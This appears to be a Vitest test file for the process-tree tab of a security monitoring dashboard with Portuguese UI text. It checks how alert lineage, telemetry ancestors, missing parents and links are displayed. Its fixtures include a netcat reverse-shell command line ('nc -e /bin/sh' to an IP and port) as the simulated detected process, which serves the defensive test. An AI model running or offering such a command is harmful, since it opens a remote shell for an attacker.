import { screen, within } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { describe, expect, it } from "vitest";
import type { EventRow, LineageNode, ProcessTree } from "../../api/types";
import { parentTreeLink } from "../investigation/EventTable";
import { gapOfGuid } from "./DeviceProcessTree";
import { deviceFixture } from "../../test/fixtures";
import {
  installFetch,
  json,
  sessionRoutes,
  type MockCall,
} from "../../test/mockFetch";
import { renderApp } from "../../test/render";

const BOOT = "1a2b3c4d";
const G_SSHD = `${BOOT}:100:50`;
const G_BASH = `${BOOT}:200:900`;
const G_NC = `${BOOT}:300:950`;
const G_SH = `${BOOT}:400:990`;

// The alert's lineage, nearest first ([0] = the process that fired), as the API serves it with alert_id.
const LINEAGE: LineageNode[] = [
  {
    guid: G_NC,
    pid: 300,
    ppid: 200,
    exe: "/usr/bin/nc",
    cmdline: "nc -e /bin/sh 10.9.9.9 4444",
    user: "ana",
  },
  {
    guid: G_BASH,
    pid: 200,
    ppid: 100,
    exe: "/usr/bin/bash",
    cmdline: "bash -i",
    user: "ana",
  },
  {
    guid: G_SSHD,
    pid: 100,
    ppid: 1,
    exe: "/usr/sbin/sshd",
    cmdline: "sshd: ana [priv]",
    user: "root",
  },
];

function exec(
  guid: string,
  parent: string,
  pid: number,
  ppid: number,
  path: string,
  cmdline: string,
) {
  return {
    event_id: `e${pid}`,
    observed_at: "2026-10-21T19:00:00Z",
    columns: {
      pid: String(pid),
      ppid: String(ppid),
      path,
      cmdline,
      process_guid: guid,
      parent_guid: parent,
    },
  };
}

const NC = exec(
  G_NC,
  G_BASH,
  300,
  200,
  "/usr/bin/nc",
  "nc -e /bin/sh 10.9.9.9 4444",
);
const BASH = exec(
  G_BASH,
  G_SSHD,
  200,
  100,
  "/usr/bin/bash",
  "bash -i (telemetria)",
);
const SH = exec(G_SH, G_NC, 400, 300, "/bin/sh", "sh");

/** The process names of the tree, top to bottom. */
function order(): string[] {
  const tree = screen.getByRole("list", {
    name: "Ancestrais, processo e filhos",
  });
  return within(tree)
    .getAllByRole("listitem")
    .map((li) =>
      (
        li.querySelector(".proc-head > button, .proc-head > strong")
          ?.textContent ?? ""
      ).trim(),
    );
}

function routes(answer: (call: MockCall) => ProcessTree) {
  return installFetch([
    ...sessionRoutes("analyst"),
    ["GET", "/api/devices/d1", () => json(200, deviceFixture())],
    ["GET", "/api/devices/d1/process-tree", (call) => json(200, answer(call))],
  ]);
}

describe("Árvore de processos por guid (aba Processos do dispositivo)", () => {
  it("uses the alert lineage as the ancestry even when the telemetry has some ancestors, root on top", async () => {
    // the telemetry only knows bash (sshd started before the retention): sshd comes from the lineage only
    routes(() => ({
      key: "guid",
      process: NC,
      ancestors: [BASH],
      children: [SH],
      lineage: LINEAGE,
    }));
    renderApp(
      `/investigacao/processos/d1?guid=${encodeURIComponent(G_NC)}&alerta=a20`,
    );
    expect(await screen.findByText("/usr/sbin/sshd")).toBeInTheDocument();
    expect(order()).toEqual([
      "/usr/sbin/sshd",
      "/usr/bin/bash",
      "/usr/bin/nc",
      "/bin/sh",
    ]);
    // the node of the same guid is the telemetry exec (merged by guid), not a duplicate
    expect(screen.getByText("bash -i (telemetria)")).toBeInTheDocument();
    expect(screen.queryByText("bash -i")).not.toBeInTheDocument();
    const current = screen
      .getByRole("list", { name: "Ancestrais, processo e filhos" })
      .querySelector('[aria-current="true"]');
    expect(current?.textContent).toContain("/usr/bin/nc");
  });

  it("keeps the root on top when the process itself is not in the telemetry", async () => {
    routes(() => ({
      key: "guid",
      process: null,
      ancestors: [],
      children: [],
      lineage: LINEAGE,
    }));
    renderApp(
      `/devices/d1?tab=processes&guid=${encodeURIComponent(G_NC)}&alert=a20`,
    );
    // the process asked for has no row: named from its guid, with the live chain at hand
    expect(
      await screen.findByRole("note", { name: "Processo sem registro" }),
    ).toHaveTextContent("PID 300");
    expect(order()).toEqual(["/usr/sbin/sshd", "/usr/bin/bash"]);
  });

  it("a pid tree without lineage shows the API ancestors (nearest first) from the root down", async () => {
    const SSHD = exec(G_SSHD, "", 100, 1, "/usr/sbin/sshd", "sshd");
    routes(() => ({
      key: "pid",
      process: null,
      ancestors: [BASH, SSHD],
      children: [],
      lineage: [],
    }));
    renderApp("/devices/d1?tab=processes&pid=300");
    expect(await screen.findByText("/usr/sbin/sshd")).toBeInTheDocument();
    expect(order()).toEqual(["/usr/sbin/sshd", "/usr/bin/bash"]);
  });

  it("picking an ancestor with a guid opens it by guid, keeping the alert while on its lineage", async () => {
    const user = userEvent.setup();
    const mock = routes((call) =>
      call.query.get("guid") === G_BASH
        ? {
            key: "guid",
            process: BASH,
            ancestors: [],
            children: [NC],
            lineage: LINEAGE,
          }
        : {
            key: "guid",
            process: NC,
            ancestors: [BASH],
            children: [SH],
            lineage: LINEAGE,
          },
    );
    renderApp(
      `/devices/d1?tab=processes&guid=${encodeURIComponent(G_NC)}&alert=a20&at=2026-10-21T19:05:00Z`,
    );
    await user.click(
      await screen.findByRole("button", { name: "/usr/bin/bash" }),
    );
    expect(
      await screen.findByRole("heading", { name: `Processo ${G_BASH}` }),
    ).toBeInTheDocument();
    const calls = mock.to("GET", "/api/devices/d1/process-tree");
    const last = calls[calls.length - 1].query;
    expect(last.get("guid")).toBe(G_BASH);
    expect(last.get("pid")).toBeNull();
    expect(last.get("alert_id")).toBe("a20");
    expect(last.get("at")).toBe("2026-10-21T19:05:00Z");
    // bash's own ancestry: the lineage from bash up (sshd), never the alert's process above it
    expect(order()).toEqual(["/usr/sbin/sshd", "/usr/bin/bash", "/usr/bin/nc"]);

    // a child off the lineage still opens by guid, without the alert (its lineage is not that one)
    await user.click(screen.getByRole("button", { name: "/usr/bin/nc" }));
    await user.click(await screen.findByRole("button", { name: "/bin/sh" }));
    await screen.findByRole("heading", { name: `Processo ${G_SH}` });
    const child = mock.to("GET", "/api/devices/d1/process-tree").at(-1)!.query;
    expect(child.get("guid")).toBe(G_SH);
    expect(child.get("alert_id")).toBeNull();
  });

  it("an older agent: the partial command line, the approximate links and the missing parent are said", async () => {
    // what the production Docker host showed: no guid, the command line is the image path, ppid without an exec
    const wget = {
      event_id: "e34698",
      observed_at: "2026-11-22T00:51:21Z",
      columns: {
        pid: "34698",
        ppid: "1777",
        uid: "101",
        euid: "4294967295",
        path: "/usr/bin/wget",
        cmdline: "/usr/bin/wget",
      },
    };
    const user = userEvent.setup();
    installFetch([
      ...sessionRoutes("analyst"),
      ["GET", "/api/devices/d1", () => json(200, deviceFixture())],
      [
        "GET",
        "/api/devices/d1/process-tree",
        () =>
          json(200, {
            key: "pid",
            process: wget,
            ancestors: [],
            children: [],
            lineage: [],
            gap: { pid: 1777, guid: "", start: null, reason: "no_identity" },
          }),
      ],
    ]);
    renderApp("/devices/d1?tab=processes&pid=34698&at=2026-11-22T00:51:21Z");
    expect(
      await screen.findByRole("heading", { name: "Processo 34698" }),
    ).toBeInTheDocument();
    expect(screen.getByText("linha de comando incompleta")).toBeInTheDocument();
    expect(
      screen.getByText(
        /Ligação aproximada: o agente não enviou a identidade deste processo \(GUID\)/,
      ),
    ).toBeInTheDocument();
    const gap = screen.getByRole("note", { name: "Pai sem registro" });
    expect(gap).toHaveTextContent("PID 1777");
    expect(gap).toHaveTextContent("o pai foi indicado só pelo PID");
    expect(
      within(gap).getByRole("link", { name: "Ver a cadeia ao vivo" }),
    ).toHaveAttribute(
      "href",
      "/investigation/live-discover/query/hunt%3Atriage_process_ancestry?v.pid=1777&os=linux",
    );
    await user.click(screen.getByRole("button", { name: "Todos os campos" }));
    const euid = screen.getByText("euid").closest(".kv-row")!;
    expect(euid).toHaveTextContent("não informado");
  });

  it("the inventory and another detection take the chain to the root; the gap is shown only when nothing covers it", async () => {
    // sh's chain: nc and bash in the telemetry, sshd missing (gap); the newest detection of nc read the host up to sshd
    const SSH = exec(G_SH, G_NC, 400, 300, "/bin/sh", "sh");
    const gap = {
      pid: 100,
      guid: G_SSHD,
      start: null,
      reason: "not_recorded" as const,
    };
    routes(() => ({
      key: "guid",
      process: SSH,
      ancestors: [NC, BASH],
      children: [],
      lineage: LINEAGE,
      lineage_alert_id: "a77",
      gap,
    }));
    renderApp(`/devices/d1?tab=processes&guid=${encodeURIComponent(G_SH)}`);
    expect(await screen.findByText("/usr/sbin/sshd")).toBeInTheDocument();
    expect(order()).toEqual([
      "/usr/sbin/sshd",
      "/usr/bin/bash",
      "/usr/bin/nc",
      "/bin/sh",
    ]);
    expect(
      screen.queryByRole("note", { name: "Pai sem registro" }),
    ).not.toBeInTheDocument();
    expect(screen.getByText(/O ancestral do topo vem da/)).toBeInTheDocument();
    expect(screen.getByRole("link", { name: "detecção" })).toHaveAttribute(
      "href",
      "/alerts/a77",
    );
  });

  it("an inventoried ancestor is marked, and a parent with no row is an open link on top", async () => {
    const AGENTD = {
      event_id: 'e35284',
      observed_at: '2026-11-29T21:00:00Z',
      columns: { pid: '35284', ppid: '1', path: '/opt/sensor/bin/sensor-agentd', action: 'snapshot',
                 process_guid: '1d6abf4f:35284:3237376', parent_guid: '1d6abf4f:1:2' },
    }; // prettier-ignore
    const CTL = exec(
      "1d6abf4f:49128:4564878",
      "1d6abf4f:35284:3237376",
      49128,
      35284,
      "/usr/bin/systemctl",
      "systemctl show",
    );
    routes(() => ({
      key: "guid",
      process: CTL,
      ancestors: [AGENTD],
      children: [],
      lineage: [],
      gap: {
        pid: 1,
        guid: "1d6abf4f:1:2",
        start: null,
        reason: "not_recorded",
      },
    }));
    renderApp(
      `/devices/d1?tab=processes&guid=${encodeURIComponent("1d6abf4f:49128:4564878")}`,
    );
    const gapNote = await screen.findByRole("note", {
      name: "Pai sem registro",
    });
    expect(gapNote).toHaveTextContent("PID 1");
    expect(order()).toEqual([
      "Pai sem registro",
      "/opt/sensor/bin/sensor-agentd",
      "/usr/bin/systemctl",
    ]);
    expect(screen.getByText("inventário")).toBeInTheDocument();
    expect(screen.getByText(/inventariado/)).toBeInTheDocument();
  });

  it("the old address redirects to the tab, keeping the process; the tab goes back to the recent list", async () => {
    const user = userEvent.setup();
    installFetch([
      ...sessionRoutes("analyst"),
      ["GET", "/api/devices/d1", () => json(200, deviceFixture())],
      [
        "GET",
        "/api/devices/d1/process-tree",
        () =>
          json(200, {
            key: "pid",
            process: NC,
            ancestors: [],
            children: [],
            lineage: [],
          }),
      ],
      [
        "POST",
        "/api/search/events",
        () => json(200, { items: [], next_cursor: null, took_ms: 1 }),
      ],
    ]);
    renderApp("/investigacao/processos/d1?pid=300&at=2026-10-21T19:00:00Z");
    expect(
      await screen.findByRole("heading", { name: "Processo 300" }),
    ).toBeInTheDocument();
    expect(
      screen.getByRole("heading", { name: "web-01", level: 1 }),
    ).toBeInTheDocument();
    expect(screen.getByRole("tab", { name: "Atividade" })).toHaveAttribute(
      "aria-selected",
      "true",
    );
    expect(screen.getByRole("link", { name: "Processos" })).toHaveAttribute(
      "aria-current",
      "page",
    );
    await user.click(
      screen.getByRole("button", { name: "Processos recentes" }),
    );
    expect(
      await screen.findByRole("heading", {
        name: "Processos iniciados nas últimas 24 horas",
      }),
    ).toBeInTheDocument();
  });

  it("the old list address goes to the devices", async () => {
    installFetch([
      ...sessionRoutes("analyst"),
      [
        "GET",
        "/api/devices",
        () => json(200, { items: [deviceFixture()], total: 1 }),
      ],
    ]);
    renderApp("/investigacao/processos");
    expect(
      await screen.findByRole("heading", { name: "Dispositivos", level: 1 }),
    ).toBeInTheDocument();
  });
});

describe("parent of an event and a process known only by its guid", () => {
  const row = (
    columns: Record<string, string>,
    feed = "process_events",
  ): EventRow => ({
    event_id: "e1",
    feed,
    device_id: "d1",
    hostname: "lab-linux-01",
    observed_at: "2026-11-29T21:50:00Z",
    received_at: null,
    time_flag: null,
    columns,
  });

  it("opens the parent by its guid, else by the parent PID at the moment; never for other feeds or init", () => {
    expect(
      parentTreeLink(
        row({
          pid: "49128",
          ppid: "35284",
          parent_guid: "1d6abf4f:35284:3237376",
        }),
      ),
    ).toBe(
      "/devices/d1?tab=processes&guid=1d6abf4f%3A35284%3A3237376&at=2026-11-29T21%3A50%3A00Z",
    );
    expect(parentTreeLink(row({ pid: "700", ppid: "650" }))).toBe(
      "/devices/d1?tab=processes&pid=650&at=2026-11-29T21%3A50%3A00Z",
    );
    expect(parentTreeLink(row({ pid: "1", ppid: "0" }))).toBeNull();
    expect(
      parentTreeLink(row({ pid: "9", ppid: "8" }, "dns_events")),
    ).toBeNull();
  });

  it("reads the pid from any guid and the start only from a Windows one", () => {
    expect(gapOfGuid("1d6abf4f:35284:3237376")).toEqual({
      pid: 35284,
      guid: "1d6abf4f:35284:3237376",
      start: null,
      reason: "not_recorded",
    });
    // 2026-11-29T18:00:00Z as FILETIME
    const ft = (
      BigInt(Date.parse("2026-11-29T18:00:00Z") / 1000) * BigInt(10_000_000) +
      BigInt("116444736000000000")
    ).toString();
    expect(gapOfGuid(`win:900:${ft}`).start).toBe("2026-11-29T18:00:00.000Z");
  });
});
